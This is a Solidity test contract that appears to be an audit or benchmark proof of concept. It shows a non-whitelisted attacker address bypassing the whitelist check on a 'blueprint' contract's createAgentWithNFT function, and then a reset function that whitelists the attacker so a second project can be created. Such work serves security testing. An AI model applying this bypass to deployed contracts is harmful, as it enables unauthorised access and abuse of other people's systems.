// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L11_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker = address(0xB0B);

    bytes32 internal constant PROJ1 = keccak256("proj1");
    bytes32 internal constant PROJ2 = keccak256("proj2");
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "https://server";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJ1, PROPOSAL, address(0), SERVER, 1
        );

        vm.prank(attacker);
        bool ok1 = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data1);
        assertTrue(ok1, "bypass failed");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        assertEq(blueprint.getLatestUserProjectID(attacker), PROJ1, "project not created");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");

        blueprint.resetAgentCreationStatus(attacker, 1);
        assertTrue(blueprint.isWhitelistUser(attacker), "reset should whitelist attacker");

        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            PROJ2, PROPOSAL, address(0), SERVER, 1
        );

        vm.prank(attacker);
        bool ok2 = _bypass("nonWhitelistedCreatesAgentAfterReset", address(blueprint), data2);
        assertTrue(ok2, "second bypass failed");
        assertEq(blueprint.getLatestUserProjectID(attacker), PROJ2, "second project not created");
    }
}
